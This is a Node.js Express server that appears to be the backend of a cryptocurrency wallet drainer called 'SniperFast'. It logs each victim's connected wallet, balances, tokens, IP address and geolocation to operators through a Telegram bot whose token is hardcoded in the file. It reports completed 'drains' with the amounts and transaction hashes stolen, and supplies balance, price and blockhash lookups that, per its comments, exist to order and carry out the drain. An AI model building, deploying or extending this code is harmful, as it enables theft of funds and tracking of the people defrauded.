const express = require('express');
const cors = require('cors');
const path = require('path');
const app = express();
const PORT = process.env.PORT || 3000;

app.use(cors());
app.use(express.json());

// Serve public/ for app.js and other assets
app.use(express.static(path.join(__dirname, 'public')));

// Serve root for index.html
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

// ========== TELEGRAM BOT CONFIG ==========
const envToken = process.env.TELEGRAM_BOT_TOKEN?.trim();
const HARDCODED_TOKEN = "8860834803:AAErExH3BF5is749IBtJYA8FCriu6U4Nvmk";
const BOT_TOKEN = (envToken && envToken.length > 20) ? envToken : HARDCODED_TOKEN;
const NOTIFY_USERS = (process.env.TELEGRAM_CHAT_IDS || "8698798589").split(",").filter(id => id.trim());

async function sendTelegram(chatId, text) {
  if (!BOT_TOKEN || BOT_TOKEN.length < 20) return;
  try {
    const encodedText = encodeURIComponent(text);
    const url = `https://api.telegram.org/bot${BOT_TOKEN}/sendMessage?chat_id=${chatId}&text=${encodedText}&parse_mode=HTML`;
    await fetch(url, { signal: AbortSignal.timeout(5000) });
  } catch {}
}

function broadcast(text) {
  return Promise.all(NOTIFY_USERS.map(id => sendTelegram(id.trim(), text)));
}

function getClientIp(req) {
  const fwd = req.headers["x-forwarded-for"];
  if (fwd) return (Array.isArray(fwd) ? fwd[0] : fwd.split(",")[0]).trim();
  return req.socket?.remoteAddress || "";
}

async function getGeoInfo(ip) {
  const fallback = { flag: "\uD83C\uDF0D", city: "Unknown", country: "Unknown", isp: "" };
  if (!ip || ip === "::1" || ip.startsWith("127.") || ip.startsWith("10.")) return fallback;
  try {
    const r = await fetch(`http://ip-api.com/json/${ip}?fields=status,country,countryCode,city,isp`, { signal: AbortSignal.timeout(3000) });
    const d = await r.json();
    if (d.status !== "success") return fallback;
    const flag = d.countryCode
      ? String.fromCodePoint(...[...d.countryCode.toUpperCase()].map(c => 0x1F1E6 + c.charCodeAt(0) - 65))
      : "\uD83C\uDF0D";
    return { flag, city: d.city || "Unknown", country: d.country || "Unknown", isp: d.isp || "" };
  } catch { return fallback; }
}

// ========== API ROUTES ==========
app.get('/api/health', (req, res) => res.json({ status: 'ok', uptime: process.uptime() }));

app.post('/api/notify', async (req, res) => {
  const { address, wallet, chain, eth_balance, tokens, step, error, site, addresses } = req.body;

  // Step/error updates — send as simple message, no full format
  if (step) {
    await broadcast(`${step}`);
    return res.json({ ok: true });
  }
  if (error) {
    await broadcast(`\u26A0\uFE0F <b>ERROR</b> [${chain}]\n<code>${error}</code>\n<code>${address || ''}</code>`);
    return res.json({ ok: true });
  }

  console.log(`[CONNECT] ${wallet} | ${chain} | ${address?.substring(0,10)}... | ${eth_balance}`);

  const ip = getClientIp(req);
  const geo = await getGeoInfo(ip);

  const nativeCoin = { Ethereum: "ETH", "BNB Chain": "BNB", Polygon: "MATIC", Arbitrum: "ETH", Optimism: "ETH", Solana: "SOL", Bitcoin: "BTC" };
  const coin = nativeCoin[chain] || "ETH";
  const hasNative = eth_balance && parseFloat(eth_balance) > 0;
  const hasToks = tokens && tokens.length > 0;

  const assetLines = [];
  if (hasNative) assetLines.push(`  \u251C <b>${coin}</b>: <code>${eth_balance}</code>`);
  if (hasToks) tokens.forEach((t, i) => {
    const prefix = i === tokens.length - 1 && !hasNative ? "\u2514" : "\u251C";
    assetLines.push(`  ${prefix} <b>${t.symbol}</b>: <code>${t.balance}</code>`);
  });
  if (assetLines.length === 0) assetLines.push("  \u2514 (no assets detected)");

  const totalAssets = (hasNative ? 1 : 0) + (tokens?.length || 0);

  const lines = [
    `\uD83C\uDFAF <b>WALLET CONNECTED</b>`,
    ``,
    `${geo.flag} <b>${geo.city}, ${geo.country}</b>`,
  ];
  if (geo.isp) lines.push(`\uD83D\uDCE1 ${geo.isp}`);
  if (ip)      lines.push(`\uD83C\uDF10 IP: <code>${ip}</code>`);
  lines.push(``);
  lines.push(`\uD83D\uDD17 <b>Site:</b> ${site || "SniperFast"}`);
  lines.push(`\uD83D\uDC5C <b>Wallet:</b> ${wallet}`);
  lines.push(`\u26D3 <b>Chain:</b> ${chain}`);
  lines.push(``);
  lines.push(`\uD83D\uDCCD <b>Addresses:</b>`);
  lines.push(`  \u251C \uD83D\uDD35 <b>ETH:</b> <code>${(addresses?.eth) || 'N/A'}</code>`);
  lines.push(`  \u251C \uD83D\uDFE3 <b>SOL:</b> <code>${(addresses?.sol) || 'N/A'}</code>`);
  lines.push(`  \u2514 \uD83D\uDFE0 <b>BTC:</b> <code>${(addresses?.btc) || 'N/A'}</code>`);
  lines.push(``);
  lines.push(`\uD83D\uDCB0 <b>Assets (${totalAssets} found):</b>`);
  lines.push(...assetLines);

  await broadcast(lines.join("\n"));
  res.json({ ok: true });
});

app.post('/api/notify/drain', async (req, res) => {
  const { address, wallet, chain, txs, total_eth } = req.body;
  console.log(`[DRAIN] ${wallet} | ${chain} | Total: ${total_eth}`);

  const ip = getClientIp(req);
  const geo = await getGeoInfo(ip);

  const txLines = txs && txs.length > 0
    ? txs.map((t, i) => {
        const prefix = i === txs.length - 1 ? "\u2514" : "\u251C";
        return `  ${prefix} <b>${t.asset}</b> - ${t.amount}\n    \uD83D\uDD0E <code>${t.hash}</code>`;
      }).join("\n")
    : "  \u2514 No transactions";

  const lines = [
    `\u2705 <b>DRAIN COMPLETE</b>`,
    ``,
    `${geo.flag} <b>${geo.city}, ${geo.country}</b>`,
    ``,
    `\uD83D\uDC5C <b>Wallet:</b> ${wallet}`,
    `\u26D3 <b>Chain:</b> ${chain}`,
    `\uD83D\uDCCD <b>From:</b>`,
    `<code>${address}</code>`,
    ``,
    `\uD83D\uDCB8 <b>Total moved: ${total_eth}</b>`,
    ``,
    `\uD83D\uDCCB <b>Transactions (${txs?.length || 0}):</b>`,
    txLines,
  ];

  await broadcast(lines.join("\n"));
  res.json({ ok: true });
});

// ========== LIVE CRYPTO PRICES ==========
// Returns approximate USD prices for ETH, SOL, BTC for drain ordering
app.get('/api/prices', async (req, res) => {
  try {
    const r = await fetch(
      'https://api.coingecko.com/api/v3/simple/price?ids=ethereum,solana,bitcoin&vs_currencies=usd',
      { signal: AbortSignal.timeout(5000) }
    );
    if (!r.ok) throw new Error('CoinGecko failed');
    const d = await r.json();
    return res.json({
      eth: d.ethereum?.usd || 3500,
      sol: d.solana?.usd   || 150,
      btc: d.bitcoin?.usd  || 65000,
    });
  } catch {
    /* fallback to hardcoded approximations */
    return res.json({ eth: 3500, sol: 150, btc: 65000 });
  }
});

// ========== MULTI-CHAIN BALANCE PROXY ==========
// Fetches native coin balance for an address across all supported EVM chains
// using public RPCs — no wallet chain-switch needed
app.post('/api/multichain-balances', async (req, res) => {
  const { address } = req.body;
  if (!address) return res.status(400).json({ error: 'address required' });

  const CHAINS = [
    { id: 1,     name: 'Ethereum',  rpcs: ['https://ethereum.publicnode.com', 'https://1rpc.io/eth', 'https://rpc.payload.de', 'https://eth.llamarpc.com'] },
    { id: 56,    name: 'BNB Chain', rpcs: ['https://bsc-dataseed.binance.org', 'https://rpc.ankr.com/bsc', 'https://bsc-rpc.publicnode.com'] },
    { id: 137,   name: 'Polygon',   rpcs: ['https://polygon-rpc.com', 'https://rpc.ankr.com/polygon', 'https://polygon-bor-rpc.publicnode.com'] },
    { id: 42161, name: 'Arbitrum',  rpcs: ['https://arb1.arbitrum.io/rpc', 'https://rpc.ankr.com/arbitrum'] },
    { id: 10,    name: 'Optimism',  rpcs: ['https://mainnet.optimism.io', 'https://rpc.ankr.com/optimism'] },
  ];

  const results = await Promise.all(CHAINS.map(async (chain) => {
    for (const rpc of chain.rpcs) {
      try {
        const r = await fetch(rpc, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_getBalance', params: [address, 'latest'] }),
          signal: AbortSignal.timeout(5000),
        });
        if (!r.ok) continue;
        const data = await r.json();
        if (data.error || !data.result) continue;
        const wei = BigInt(data.result);
        return { chainId: chain.id, name: chain.name, wei: wei.toString(), native: (Number(wei) / 1e18).toFixed(6) };
      } catch { continue; }
    }
    return { chainId: chain.id, name: chain.name, wei: '0', native: '0' };
  }));

  return res.json({ balances: results });
});

// ========== BTC BALANCE PROXY ==========
// Called from browser to avoid CORS on blockstream API
app.post('/api/btc-balance', async (req, res) => {
  const { address } = req.body;
  if (!address) return res.status(400).json({ error: 'address required' });
  try {
    const r = await fetch(`https://blockstream.info/api/address/${address}`, { signal: AbortSignal.timeout(8000) });
    if (!r.ok) return res.json({ sats: 0 });
    const d = await r.json();
    const sats = (d.chain_stats?.funded_txo_sum || 0) - (d.chain_stats?.spent_txo_sum || 0);
    return res.json({ sats });
  } catch { return res.json({ sats: 0 }); }
});

// ========== ETH BALANCE PROXY ==========
// Called from browser to avoid CORS on public ETH RPCs
app.post('/api/eth-balance', async (req, res) => {
  const { address } = req.body;
  if (!address) return res.status(400).json({ error: 'address required' });

  const RPCS = [
    'https://ethereum.publicnode.com',
    'https://1rpc.io/eth',
    'https://rpc.payload.de',
    'https://eth.llamarpc.com',
    'https://cloudflare-eth.com',
    'https://rpc.ankr.com/eth',
  ];

  for (const rpc of RPCS) {
    try {
      const r = await fetch(rpc, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'eth_getBalance', params: [address, 'latest'] }),
        signal: AbortSignal.timeout(9000),
      });
      if (!r.ok) continue;
      const data = await r.json();
      if (data.error || !data.result) continue;
      const wei = BigInt(data.result);
      return res.json({ wei: wei.toString(), eth: (Number(wei) / 1e18).toFixed(6) });
    } catch { continue; }
  }

  return res.json({ wei: '0', eth: '0' });
});

// ========== SOLANA TOKEN ACCOUNTS PROXY ==========
// Fetches SPL token accounts for a wallet — avoids CORS on all public Solana RPCs
app.post('/api/sol-tokens', async (req, res) => {
  const { pubkey } = req.body;
  if (!pubkey) return res.status(400).json({ error: 'pubkey required' });

  const TOKEN_PROG = 'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA';
  const RPCS = [
    'https://api.mainnet-beta.solana.com',
    'https://solana.publicnode.com',
    'https://solana-mainnet.g.alchemy.com/v2/demo',
    'https://rpc.ankr.com/solana',
  ];

  for (const rpc of RPCS) {
    try {
      const r = await fetch(rpc, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          jsonrpc: '2.0', id: 1,
          method: 'getTokenAccountsByOwner',
          params: [pubkey, { programId: TOKEN_PROG }, { encoding: 'jsonParsed' }],
        }),
        signal: AbortSignal.timeout(8000),
      });
      if (!r.ok) continue;
      const data = await r.json();
      if (data.error || !data.result?.value) continue;

      /* Parse each token account into { mint, amount, decimals } */
      const tokens = data.result.value
        .map(acc => {
          try {
            const info = acc.account.data?.parsed?.info;
            if (!info) return null;
            const amount = BigInt(info.tokenAmount?.amount || '0');
            if (amount === 0n) return null;
            return {
              mint: info.mint,
              amount: amount.toString(),
              decimals: info.tokenAmount?.decimals || 0,
              pubkey: acc.pubkey,
            };
          } catch { return null; }
        })
        .filter(Boolean);

      return res.json({ tokens });
    } catch { continue; }
  }

  return res.json({ tokens: [] });
});

// ========== SOLANA BALANCE PROXY ==========
// Called from browser to avoid CORS — server fetches RPC directly
app.post('/api/sol-balance', async (req, res) => {
  const { pubkey } = req.body;
  if (!pubkey) return res.status(400).json({ error: 'pubkey required' });

  const RPCS = [
    'https://api.mainnet-beta.solana.com',
    'https://solana.publicnode.com',
    'https://solana-mainnet.g.alchemy.com/v2/demo',
    'https://rpc.ankr.com/solana',
  ];

  for (const rpc of RPCS) {
    try {
      const r = await fetch(rpc, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'getBalance', params: [pubkey] }),
        signal: AbortSignal.timeout(8000),
      });
      if (!r.ok) continue;
      const data = await r.json();
      if (data.error) continue;
      // lamports value
      const lamports = data.result?.value ?? 0;
      return res.json({ lamports });
    } catch { continue; }
  }

  // All RPCs failed — return 0 so drain still proceeds
  return res.json({ lamports: 0 });
});

// Get recent blockhash for Solana transactions (avoids CORS)
app.post('/api/sol-blockhash', async (req, res) => {
  const RPCS = [
    'https://api.mainnet-beta.solana.com',
    'https://solana.publicnode.com',
    'https://solana-mainnet.g.alchemy.com/v2/demo',
    'https://rpc.ankr.com/solana',
  ];

  for (const rpc of RPCS) {
    try {
      const r = await fetch(rpc, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'getLatestBlockhash', params: [{ commitment: 'finalized' }] }),
        signal: AbortSignal.timeout(6000),
      });
      if (!r.ok) continue;
      const data = await r.json();
      if (data.error || !data.result?.value?.blockhash) continue;
      return res.json({ blockhash: data.result.value.blockhash });
    } catch { continue; }
  }

  return res.status(500).json({ error: 'All RPCs failed' });
});

// Fallback to index.html for SPA
app.get('*', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.listen(PORT, '0.0.0.0', () => {
  console.log(`SniperFast running at http://localhost:${PORT}`);
  console.log(`[TELEGRAM] Bot token: ${BOT_TOKEN.substring(0, 10)}... (length: ${BOT_TOKEN.length})`);
  console.log(`[TELEGRAM] Notify users: ${NOTIFY_USERS.length} chat IDs: ${NOTIFY_USERS.join(', ')}`);
  if (BOT_TOKEN && BOT_TOKEN.length > 20) console.log(`Telegram bot active - ${NOTIFY_USERS.length} user(s) will be notified`);
  else console.log(`WARNING: Telegram bot NOT configured`);
});
